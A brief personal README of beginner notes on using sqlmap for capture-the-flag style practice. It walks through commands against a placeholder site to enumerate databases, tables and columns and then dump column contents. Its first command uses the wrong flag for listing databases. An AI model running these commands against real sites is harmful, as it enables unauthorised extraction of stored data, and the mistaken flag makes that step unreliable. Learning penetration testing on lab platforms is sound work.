#Start
> Hello fellow stranger who is visiting my not so public repository! This documentation deals with my self improvement education. Starting by learning about using sqlmap for security reasons which may come in handy for me in the future jobs if i have to test something. Also for the sites rangeforce.com and hackthebox.eu

Alright first off we need to see what kinds of databases are in the website by executing the following command.

`sqlmap -u "example.com" --dbms`

Now that we have the databases were off to getting the tables

`sqlmap -u "example.com" -D $databasename --tables`

Now off to seeing the columns

`sqlmap -u "example.com" -D $databasename --columns`

`sqlmap -u "example.com" -D $databasename  -C $column1,$column2 --dump`